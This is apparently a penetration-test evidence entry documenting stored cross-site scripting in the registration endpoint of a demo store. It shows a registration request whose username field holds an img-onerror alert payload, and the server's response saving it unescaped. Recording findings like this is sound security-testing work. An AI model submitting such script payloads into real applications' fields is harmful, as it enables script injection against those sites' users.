## Evidence: xss-username — Stored XSS via Username on Registration

### Request
POST /api/v1/auth/register HTTP/1.1
Host: duck-store.escape.tech
Content-Type: application/json

{"username":"<img src=x onerror=alert(1)>","email":"xss@example.test","password":"Password1!"}

### Response
HTTP/1.1 201 Created
Content-Type: application/json

{"id":"00000000-0000-0000-0000-000000000099","username":"<img src=x onerror=alert(1)>","role":"user"}
